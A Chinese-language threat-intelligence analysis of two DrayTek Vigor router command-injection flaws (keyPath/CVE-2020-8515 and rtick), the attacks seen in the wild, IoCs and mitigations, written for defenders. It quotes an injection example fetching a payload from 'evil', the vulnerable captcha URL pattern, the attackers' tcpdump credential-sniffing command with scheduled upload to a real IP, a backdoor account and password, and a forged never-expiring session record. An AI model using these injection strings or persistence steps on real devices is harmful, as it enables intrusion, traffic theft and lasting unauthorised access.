---
title: DrayTek Vigor 企业级路由器/交换机双 0-day 命令注入漏洞深度分析
description: 深度分析 DrayTek Vigor 企业级路由器/交换机两个在野 0-day 命令注入漏洞（keyPath 与 rtick）的成因、利用链、多个攻击团伙的实战行为（流量窃听、SSH
  后门、Web Session 后门、系统账号创建、DDoS 僵尸网络招募）及完整 IoC 与缓解建议。补充 Check Point 2020 年 4 月全球威胁指数中
  CVE-2020-8515 排名第三大被利用漏洞，影响全球 40% 组织的威胁情报数据，以及 Hoaxcalls 僵尸网络利用该漏洞进行 DDoS 攻击的实战情况。
category: program-analysis
tags:
- DrayTek
- Vigor
- 0-day
- 命令注入
- keyPath
- rtick
- CVE-2020-8515
- 360 Netlab
- IoT 安全
- 在野利用
- 威胁情报
- 僵尸网络
- 路由器漏洞
- CPE 设备
- 流量窃听
- SSH 后门
- Web Session 后门
- 持久化
- Check Point
- 全球威胁指数
- Hoaxcalls
- DDoS
date: '2020-02-10'
updated: '2026-11-23'
---

## 概述

2019 年 12 月 4 日起，360 Netlab 未知威胁检测系统持续监测到**多个独立攻击团伙**利用 DrayTek Vigor 企业级宽带 CPE 设备（路由器/交换机）的两个 0-day 命令注入漏洞实施在野攻击。攻击行为包括：窃听设备网络流量（FTP、SMTP、IMAP、POP3 端口）、开启 SSH 后门端口、植入永不过期的 Web Session 后门、创建系统级后门账号、招募设备加入 DDoS 僵尸网络。

2019 年 12 月 25 日，360 Netlab 通过 Twitter 披露攻击 IoC 特征并协助相关国家 CERT 应急处置。2020 年 2 月 10 日，厂商 DrayTek 发布安全公告并推出修复固件版本 **1.5.1**。

> **Check Point 2020 年 4 月全球威胁指数补充**：CVE-2020-8515（DrayTek Vigor 路由器/交换机 HTTP 载荷命令行注入漏洞）在 2020 年 4 月 Check Point 全球威胁指数中排名**第三大被利用漏洞**，影响全球 **40% 的组织**。该漏洞被归类为 "HTTP Payload Command Injection"，主要通过利用 DrayTek 设备的零日漏洞发起攻击。这印证了 360 Netlab 此前披露的在野利用规模与严重程度。

> **Hoaxcalls 僵尸网络实战利用情况**：据外媒报道，Hoaxcalls 僵尸网络正在利用 CVE-2020-8515 攻击 DrayTek 路由器，将受感染设备招募为 DDoS 攻击节点。该僵尸网络同时针对 Grandstream UCM6200 系列设备的 CVE-2020-5722（SQL 注入，CVSS 9.8）实施攻击，显示其具备多漏洞并行利用、跨厂商设备感染的能力。

> 原文来源：360 Netlab 博客《Two Zero-days Are Targeting DrayTek Broadband CPE Devices》  
> 作者：马延龙、叶根深、刘宏达  
> 威胁情报来源：Check Point Research 2020 年 4 月《全球威胁指数》报告、微信公众号归档文章《快报⁹⁴丨Hoaxcalls僵尸网络针对Grandstream设备中关键漏洞》

## 漏洞分析

两个漏洞均位于 `/www/cgi-bin/mainfunction.cgi` 程序中，对应的 Web Server 为 `/usr/sbin/lighttpd`。360 Netlab 通过 **Firmware Total 系统** 进行固件级漏洞定位与模拟验证。

### keyPath 命令注入（CVE-2020-8515）

| 属性 | 详情 |
|------|------|
| **漏洞类型** | 未授权远程命令执行 |
| **CVE 编号** | CVE-2020-8515 |
| **CVSS 评分** | 9.8 (Critical) |
| **攻击向量** | 登录接口 `formLogin()` 处理 `keyPath` 参数 |
| **根因** | `keyPath` 字段用于指定 RSA 私钥文件后缀，拼接路径 `/tmp/rsa/private_key_<keyPath>` 并拼接进 `openssl` 解密命令，缺乏对危险字符的完善过滤 |
| **利用条件** | 无需认证，直接发送含恶意 `keyPath` 的登录请求 |
| **修复方案** | v1.5.1 限定 `keyPath` 长度 ≤ 30，仅允许十六进制字符 |
| **Check Point 威胁指数排名** | 2020 年 4 月全球第三大被利用漏洞，影响 40% 组织 |
| **已知利用团伙** | 攻击者 A（流量窃听）、Hoaxcalls 僵尸网络（DDoS 招募） |

**利用链还原**  
1. 前端使用 RSA 公钥加密用户名/密码，通过 `keyPath` 指定私钥后缀  
2. `formLogin()` 检测 `keyPath` 非空 → 拼接私钥路径 `/tmp/rsa/private_key_<keyPath>`  
3. 用户名/密码 Base64 解码写入 `/tmp/rsa/binary_login`  
4. 拼接命令 `openssl rsautl -decrypt -inkey /tmp/rsa/private_key_<keyPath> -in /tmp/rsa/binary_login` 执行解密  
5. 读取解密结果验证凭据  
6. **注入点**：`keyPath` 可闭合命令注入任意 Shell 指令（如 `; wget http://evil/payload; `）

### rtick 命令注入（CVE 待分配）

| 属性 | 详情 |
|------|------|
| **漏洞类型** | 未授权远程命令执行 |
| **攻击向量** | 获取验证码接口 `formCaptcha()` 处理 `rtick` 参数 |
| **根因** | `rtick`（时间戳）未经过滤直接拼接进 `/usr/sbin/captcha` 程序调用，生成文件名 `<rtick>.gif` |
| **利用条件** | 无需认证，访问验证码接口即可触发 |
| **修复方案** | v1.5.1 限定 `rtick` 仅允许数字字符 `[0-9]` |
| **已知利用团伙** | 攻击者 B（持久化后门） |

**利用链还原**  
1. 攻击者请求 `/cgi-bin/mainfunction.cgi?action=formCaptcha&rtick=<payload>`  
2. `formCaptcha()` 直接拼接命令 `/usr/sbin/captcha <rtick>.gif`  
3. **注入点**：`rtick` 可注入命令分隔符（`; `、`&& `、回车符等）执行任意指令

## 在野攻击行为分析

### 攻击者 A（利用 keyPath 漏洞 / CVE-2020-8515）

**核心目的**：长期窃听目标网络敏感流量（凭据、邮件、文件传输）。

| 步骤 | 行为 | 细节 |
|------|------|------|
| 1 | 投递首阶段脚本 | `http://103.82.143.51:58172/vig/tcpst1` |
| 2 | 投递后续脚本 | `http://103.82.143.51:58172/vi1` 、 `http://103.82.143.51:58172/vig/mailsend.sh1` |
| 3 | 部署流量窃听 | 脚本 `/etc/mailsend.sh` 调用 `tcpdump` 监听**所有网卡**，抓取端口 **21 (FTP)、25 (SMTP)、143 (IMAP)、110 (POP3)** 流量 |
| 4 | 抓包命令 | `/usr/sbin/tcpdump -i any -n -nn port 21 or port 25 or port 143 or port 110 -s 65535 -w /data/firewall.pcap &` |
| 5 | 定时外传 | 每周一、三、五 00:00 通过 crontab 上传 `/data/firewall.pcap` 至 `https://103.82.143.51:58443/uploLSkciajUS.php` |

> **关联背景**：此类流量窃听行为常见于针对企业网关的 **APT 级持久化攻击**，参考 [[360-netlab-fiber-router-zero-day-botnet-exploitation]] 中 Moobot/Gafgyt/Fbot 僵尸网络利用 GPON 路由器 0-day 的流量劫持手法。Check Point 指出该漏洞在 2020 年 4 月影响全球 40% 组织，显示攻击面极广。

### 攻击者 B（利用 rtick 漏洞）

**核心目的**：建立多层持久化访问通道（Web Session、SSH、系统账号）。

| 行为 | 技术细节 |
|------|----------|
| **植入 Web Session 后门** | 向 `/var/session.json` 写入两组 `updatetime=0` 的会话记录，利用设备“Auto-Logout: Disable”机制实现**永不过期 Session**（除非设备重启） |
| **开启 SSH 后门端口** | 在 TCP **22335** 与 **32459** 端口启动 SSH 服务，供远程登录 |
| **创建系统后门账号** | 账号 `wuwuhanhan`，密码 `caonimuqin`，写入 `/etc/passwd` / `/etc/shadow` |

> **技术细节补充**：Web Session 永不过期机制源于设备会话管理逻辑——当 `updatetime=0` 时对应“禁用自动登出”功能。此类**会话固定/会话劫持**技术在 IoT 设备中常见，参考 [[iot-firmware-backdoor-detection-analysis]] 中“隐藏管理界面/特定 URL 触发”后门类型。

### Hoaxcalls 僵尸网络（利用 keyPath 漏洞 / CVE-2020-8515）

**核心目的**：招募设备加入僵尸网络，发起分布式拒绝服务 (DDoS) 攻击。

| 特征 | 详情 |
|------|------|
| **僵尸网络名称** | Hoaxcalls |
| **利用漏洞** | CVE-2020-8515 (DrayTek Vigor)、CVE-2020-5722 (Grandstream UCM6200 SQL注入) |
| **攻击目标** | DrayTek Vigor 企业级路由器/交换机、Grandstream UCM6200 系列 IP PBX |
| **利用后行为** | 感染设备植入恶意代码，纳入僵尸网络节点池，用于发起 DDoS 攻击 |
| **跨厂商利用** | 同时利用两家厂商设备的不同类型漏洞（命令注入 + SQL 注入），显示攻击者具备多漏洞武器化与自动化投递能力 |
| **Grandstream 漏洞详情** | CVE-2020-5722，未经身份验证的远程 SQL 注入，可导致 root 权限 Shell 命令执行（版本 < 1.0.19.20）或密码恢复邮件 HTML 注入（版本 < 1.0.20.17） |

> **威胁情报关联**：Hoaxcalls 僵尸网络的多漏洞并行利用模式，与 [[360-netlab-fiber-router-zero-day-botnet-exploitation]] 中 Moobot/Gafgyt/Fbot 同时利用 GPON 路由器 0-day 的行为一致，均体现僵尸网络运营者“广撒网、快速武器化、跨设备型号感染”的运营特征。参考 [[huoluan-botnet-campaign-analysis]] 中祸乱僵尸网络通过软件供应链投毒的多渠道分发模式。

## Web Session 后门技术深度解析

360 Netlab 通过分析攻击者 B 的在野 PoC 发现：

- DrayTek Vigor 设备 Session 存储于 `/var/session.json`
- 字段 `updatetime` 为 Unix 时间戳，正常会话定期更新该值
- **当 `updatetime = 0` 时，前端逻辑判定为“Auto-Logout: Disable”**，会话永不超时
- 攻击者直接写入伪造 Session 记录，无需破解现有会话 ID，实现**免密持久化登录**

```json
// 攻击者植入的 Session 记录示例
{
  "session_id": "<attacker_generated>",
  "username": "admin",
  "updatetime": 0,
  "ip": "<attacker_ip>",
  "user_agent": "<attacker_ua>"
}
```

> **防御启示**：IoT 设备应避免在客户端可控字段中存储权限判定逻辑，会话有效性应完全由服务端签名/加密 Cookie 或服务端存储会话状态决定。参考 [[cookie-security-fundamentals]] 中“仅靠 Cookie 认证、HttpOnly 缺失、路径覆盖攻击”风险模型。

## 攻击时间线

| 时间 | 事件 |
|------|------|
| 2019-12-04 | 360 Netlab 首次捕获在野攻击流量 |
| 2019-12-25 | 360 Netlab 披露 IoC、协助 CERT 应急 |
| 2020-02-10 | DrayTek 发布安全公告与固件 v1.5.1 修复两漏洞 |
| 2020-04 | Check Point 发布 4 月全球威胁指数，CVE-2020-8515 排名第三，影响全球 40% 组织 |
| 2020-04 后续 | Hoaxcalls 僵尸网络持续利用 CVE-2020-8515 招募 DrayTek 设备，并行利用 Grandstream CVE-2020-5722 |

## 受影响固件版本

> 厂商公告未给出完整型号清单，建议**所有运行 v1.5.1 之前固件的 DrayTek Vigor 企业级路由器/交换机**均视为受影响，立即升级。

## IoC 清单

### 恶意下载 URL

| URL | 用途 | 关联团伙 |
|-----|------|----------|
| `http://103.82.143.51:58172/vig/tcpst1` | 攻击者 A 首阶段载荷 | 攻击者 A |
| `http://103.82.143.51:58172/vi1` | 攻击者 A 二阶段载荷 | 攻击者 A |
| `http://103.82.143.51:58172/vig/mailsend.sh1` | 攻击者 A 流量窃听脚本 | 攻击者 A |
| `https://103.82.143.51:58443/LSOCAISJDANSB.php` | 攻击者 A 数据外传端点（备用） | 攻击者 A |
| `https://103.82.143.51:58443/uploLSkciajUS.php` | 攻击者 A 数据外传端点（主用） | 攻击者 A |

> **注意**：Hoaxcalls 僵尸网络的下载 URL 与 C2 地址在公开报道中未给出，建议结合网络流量异常（向未知 IP 下载可执行文件、异常 DDoS 流量）进行排查。

### 恶意 IP

| IP | 角色 | 备注 |
|----|------|------|
| `103.82.143.51` | C2 / 载荷分发 / 数据外传 | 端口 58172 (HTTP)、58443 (HTTPS)，关联攻击者 A |

### 后门指标

| 指标 | 判定方法 | 关联团伙 |
|------|----------|----------|
| `tcpdump` 进程监听 21/25/143/110 端口 | `ps aux \| grep tcpdump`、`netstat -anp \| grep tcpdump` | 攻击者 A |
| SSH 服务监听 22335 / 32459 端口 | `netstat -anp \| grep -E '22335\|32459'` | 攻击者 B |
| 系统存在账号 `wuwuhanhan` | `id wuwuhanhan`、`grep wuwuhanhan /etc/passwd` | 攻击者 B |
| `/var/session.json` 含 `updatetime=0` 记录 | `cat /var/session.json \| grep updatetime` | 攻击者 B |
| 设备异常发起大量出站 DDoS 流量 | 流量审计、NetFlow 分析 | Hoaxcalls |

### 文件哈希（MD5）

> 原文未给出具体 MD5，建议对上述下载 URL 对应文件计算哈希后纳入威胁情报平台。

## 缓解与处置建议

1. **立即升级固件**至 **v1.5.1** 或更高版本（厂商官网下载）。
2. **排查主机痕迹**：
   - 检查是否存在 `tcpdump` 进程及 `/data/firewall.pcap` 文件
   - 检查 SSH 非常用端口（22335、32459）监听情况
   - 检查系统账号 `wuwuhanhan` 是否存在
   - 检查 `/var/session.json` 是否含异常 `updatetime=0` 会话
   - 检查设备是否有异常出站流量、高 CPU 占用、未知进程运行
3. **网络层封锁**：在边界防火墙/IDS/IPS 封锁 `103.82.143.51` 及相关恶意 URL。
4. **流量审计**：回溯网络流量日志，排查是否有向上述 IP/URL 的历史连接，以及异常 DDoS 流量特征。
5. **凭据轮换**：若设备曾被攻破，假设所有经过该设备的 FTP/SMTP/IMAP/POP3 凭据已泄露，强制全员修改密码。
6. **加固配置**：
   - 禁用 WAN 侧管理界面访问
   - 启用 HTTPS 管理、修改默认端口
   - 配置强密码、启用双因子认证（若支持）
   - 定期导出配置备份离线保存

> **最佳实践参考**：路由器/网关设备加固清单可参考 [[nginx-security-hardening-guide]]、[[apache-security-hardening-guide]] 中“非 root 运行、目录访问控制、日志审计、隐藏版本号”等通用原则；IoT 设备固件级后门检测流程参考 [[iot-firmware-backdoor-detection-analysis]]。

## 威胁情报关联分析

### Check Point 2020 年 4 月全球威胁指数关键发现

根据 Check Point Research 发布的 2020 年 4 月《全球威胁指数》报告：

1. **CVE-2020-8515 排名第三**：该漏洞作为 "HTTP Payload Command Injection" 类别，影响全球 **40% 的组织**，仅次于：
   - MVPower DVR 远程代码执行（影响 46% 组织）
   - OpenSSL TLS/DTLS Heartbeat 信息泄露/Heartbleed（影响 41% 组织）

2. **攻击载体演变**：COVID-19 相关垃圾邮件活动大量传播 AgentTesla 新变种（窃取 Wi-Fi 密码、Outlook 凭证），Dridex 银行木马跃居榜首（影响 4% 组织），显示攻击者聚焦窃取凭证与业务数据。

3. **漏洞利用常态化**："MVPower DVR RCE"、"OpenSSL Heartbleed"、"DrayTek CVE-2020-8515" 三大漏洞长期占据被利用漏洞榜单前三，说明**老旧高危漏洞与新披露零日漏洞并存**的威胁格局。

### Hoaxcalls 僵尸网络多漏洞并行利用分析

1. **漏洞组合**：CVE-2020-8515 (DrayTek 命令注入) + CVE-2020-5722 (Grandstream SQL 注入)
2. **利用链差异**：
   - DrayTek：命令注入 → 直接 Shell 执行 → 下载僵尸程序
   - Grandstream：SQL 注入 → 命令执行/HTML 注入 → 设备控制
3. **统一目标**：均指向将设备纳入 Hoaxcalls 僵尸网络，用于 DDoS 攻击
4. **运营特征**：
   - 快速武器化：漏洞披露/修复后短时间内投入利用
   - 跨厂商：不局限于单一厂商设备，扩大感染面
   - 自动化投递：疑似具备自动化扫描、利用、投递链路

> **战略启示**：组织需建立持续的漏洞资产测绘与补丁管理体系，重点关注网络边界设备（路由器、VPN、防火墙、IP PBX）的零日/近期披露漏洞。参考 [[vulnerability-mining-recon-aiqicha-fofa]] 资产测绘方法论与 [[src-asset-collection-vulnerability-hunting-workflow]] 持续化监控流程。

## 交叉引用与延伸阅读

- [[360-netlab-fiber-router-zero-day-botnet-exploitation]] — 360 Netlab 披露的光纤路由器 GPON 0-day 命令注入被僵尸网络利用分析，攻击面与利用后行为（下载脚本、开启后门、流量劫持）高度相似。
- [[iot-firmware-backdoor-detection-analysis]] — IoT 固件后门四大典型模式（Telnet 隐匿、隐藏 Web 界面、特定 URL 触发、魔法包激活），本案中“Web Session 后门+SSH 后门+系统账号”属变种组合。
- [[iot-reconnaissance-information-gathering]] — 攻击者在利用 0-day 前通常会通过 ZoomEye/FOFA/Shodan 进行资产测绘，建议结合资产测绘语法排查本组织暴露面。
- [[supply-chain-attack-fundamentals]] — 网关设备属供应链核心节点，一旦失陷可横向渗透内网、窃听所有业务流量，风险放大效应显著。
- [[vulnerability-mining-recon-aiqicha-fofa]] — 从企业工商信息到 FOFA 语法构造的漏洞挖掘侦察方法论，可用于自查同类设备资产。
- [[cookie-security-fundamentals]] — Session 固定/会话劫持原理与防御体系，对理解本案 `updatetime=0` 绕过机制有参考价值。
- [[backdoor-persistence-techniques]] — 系统梳理 WebShell、系统账号、计划任务、SSH 后门等持久化技术，本案覆盖其中三类。
- [[0x6270-hvv-vulnerability-threat-intelligence]] — HVV 护网行动期间的漏洞威胁情报汇总，含网络边界设备零日漏洞应急响应参考。
- [[huoluan-botnet-campaign-analysis]] — 祸乱僵尸网络通过软件供应链投毒的多渠道分发模式，对比 Hoaxcalls 多漏洞并行利用的运营差异。

## 附录：厂商公告与致谢

- DrayTek 官方安全公告（2020-02-10）：修复 `keyPath` 与 `rtick` 两处命令注入，发布固件 v1.5.1。
- 360 Netlab 博客原文：https://blog.netlab.360.com/two-zero-days-are-targeting-draytek-broadband-cpe-devices/
- Twitter 披露：[1] [2]（原文链接）
- Check Point Research 2020 年 4 月《全球威胁指数》报告
- 微信公众号归档文章：《快报⁹⁴丨Hoaxcalls僵尸网络针对Grandstream设备中关键漏洞》

---

> **页面维护提示**：若后续分配 CVE 编号、厂商发布新版本、或出现新攻击变种（如 Hoaxcalls 新 IoC、新利用漏洞），请及时更新“受影响固件版本”“IoC 清单”“缓解建议”章节，并在时间线追加记录。

## 来源

- [360-IoT安全-201908-202107_05](../sources/360-IoT安全-201908-202107_05.md)
- Check Point Research 2020 年 4 月《全球威胁指数》报告（微信归档文章）
- [360数字安全-202001-202009_162](../sources/360数字安全-202001-202009_162.md)
- 微信公众号归档文章：《快报⁹⁴丨Hoaxcalls僵尸网络针对Grandstream设备中关键漏洞》
- [360数字安全-202001-202009_224](../sources/360数字安全-202001-202009_224.md)
